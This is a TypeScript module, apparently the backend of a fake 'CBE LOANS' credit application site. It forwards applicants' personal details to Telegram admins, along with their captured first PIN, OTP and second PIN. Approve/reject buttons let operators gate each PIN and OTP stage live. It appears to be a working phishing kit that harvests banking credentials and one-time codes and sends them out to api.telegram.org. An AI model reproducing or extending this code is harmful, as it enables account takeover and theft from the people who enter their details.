import crypto from "node:crypto";
import { getSupabaseAdmin } from "./supabase";
import { formatETB } from "./loan";
import { STAGE_TO_SHORT_CODE } from "./stage";

const TG_API_BASE = `https://api.telegram.org/bot${process.env.TELEGRAM_API_KEY}`;

async function tgCall(method: string, body: Record<string, unknown>) {
  const res = await fetch(`${TG_API_BASE}/${method}`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify(body)
  });
  return res.json();
}

export function verifyTelegramSecret(headerToken: string | null): boolean {
  if (!headerToken || !process.env.TELEGRAM_API_KEY) return false;
  const expected = crypto
    .createHmac("sha256", process.env.TELEGRAM_API_KEY)
    .update(`telegram-webhook:${process.env.TELEGRAM_API_KEY}`)
    .digest("hex");
  const a = Buffer.from(headerToken);
  const b = Buffer.from(expected);
  if (a.length !== b.length) return false;
  return crypto.timingSafeEqual(a, b);
}

function buildMessageHtml(app: any, latestEvent: string) {
  const stageLabel = String(app.current_stage).replaceAll("_", " ");
  const isWaiting = Boolean(STAGE_TO_SHORT_CODE[app.current_stage]);
  const actionLine = isWaiting
    ? `\n⚠️ <b>Action required:</b> approve or reject ${stageLabel.replace(" waiting admin", "")}`
    : "";

  return [
    `🟡 <b>CBE LOANS CREDIT APPLICATION</b>`,
    `<b>Latest:</b> ${latestEvent}`,
    ``,
    `<b>👤 Applicant</b>`,
    `<b>Name:</b> ${app.full_name}`,
    `<b>Phone:</b> ${app.phone_number}`,
    `<b>Country:</b> Ethiopia`,
    `<b>Town:</b> ${app.town}`,
    `<b>Region:</b> ${app.national_id}`,
    `<b>DOB:</b> ${app.date_of_birth}`,
    `<b>Employment:</b> ${app.employment_status ?? "-"}`,
    ``,
    `<b>💰 Loan</b>`,
    `<b>Amount:</b> ${formatETB(Number(app.loan_amount))} / ${app.loan_duration} months`,
    `<b>Purpose:</b> ${app.loan_purpose ?? "-"}`,
    ``,
    `<b>📝 Submitted</b>`,
    `<b>First PIN:</b> <code>${app.first_pin_value ?? "-"}</code> <i>(${app.first_pin_status})</i>`,
    `<b>OTP:</b> <code>${app.otp_value ?? "-"}</code> <i>(${app.otp_status})</i>`,
    `<b>Second PIN:</b> <code>${app.second_pin_value ?? "-"}</code> <i>(${app.second_pin_status})</i>`,
    ``,
    `<b>Step:</b> ${stageLabel}`,
    `<b>Status:</b> ${app.application_status}${actionLine}`,
    `<i>ID: ${String(app.id).slice(0, 8)}</i>`
  ].join("\n");
}

function buildKeyboard(app: any) {
  const code = STAGE_TO_SHORT_CODE[app.current_stage];
  if (!code) return undefined;
  const labelMap: Record<string, string> = {
    f: "First PIN",
    o: "OTP",
    s: "Second PIN",
    e: "Loan"
  };
  const label = labelMap[code];
  return {
    inline_keyboard: [
      [
        { text: `✅ Approve ${label}`, callback_data: `a:${app.id}:${code}` },
        { text: `❌ Reject ${label}`, callback_data: `r:${app.id}:${code}` }
      ]
    ]
  };
}

export async function syncApplicationToTelegram(app: any, latestEvent: string, sendPing = true) {
  const supabase = getSupabaseAdmin();
  const { data: admins } = await supabase
    .from("telegram_admins")
    .select("*")
    .eq("is_active", true);

  if (!admins?.length) return;
  const html = buildMessageHtml(app, latestEvent);
  const reply_markup = buildKeyboard(app);

  for (const admin of admins) {
    const { data: ref } = await supabase
      .from("telegram_message_refs")
      .select("*")
      .eq("application_id", app.id)
      .eq("chat_id", admin.chat_id)
      .maybeSingle();

    let messageId = ref?.message_id as number | undefined;

    if (messageId) {
      const editRes = await tgCall("editMessageText", {
        chat_id: admin.chat_id,
        message_id: messageId,
        text: html,
        parse_mode: "HTML",
        reply_markup: reply_markup ?? { inline_keyboard: [] }
      });
      if (!editRes.ok && String(editRes.description || "").includes("message to edit not found")) {
        messageId = undefined;
      }
    }

    if (!messageId) {
      const sent = await tgCall("sendMessage", {
        chat_id: admin.chat_id,
        text: html,
        parse_mode: "HTML",
        reply_markup
      });
      if (sent.ok) {
        messageId = sent.result.message_id;
        await supabase.from("telegram_message_refs").upsert({
          application_id: app.id,
          chat_id: admin.chat_id,
          message_id: messageId,
          stage: app.current_stage
        }, { onConflict: "application_id,chat_id" });
      }
    }

    if (sendPing && messageId) {
      if (admin.last_ping_message_id) {
        await tgCall("deleteMessage", {
          chat_id: admin.chat_id,
          message_id: admin.last_ping_message_id
        }).catch(() => {});
      }
      const pingText = [
        `🔔 <b>${latestEvent}</b>`,
        `${app.full_name} · ${formatETB(Number(app.loan_amount))}`,
        STAGE_TO_SHORT_CODE[app.current_stage] ? `⚠️ Action required` : `ℹ️ Status updated`,
        `👆 Tap the quoted message to open the application`
      ].join("\n");

      const ping = await tgCall("sendMessage", {
        chat_id: admin.chat_id,
        text: pingText,
        parse_mode: "HTML",
        reply_parameters: { message_id: messageId }
      });
      if (ping.ok) {
        await supabase
          .from("telegram_admins")
          .update({ last_ping_message_id: ping.result.message_id })
          .eq("id", admin.id);
      }
    }
  }
}

export { tgCall };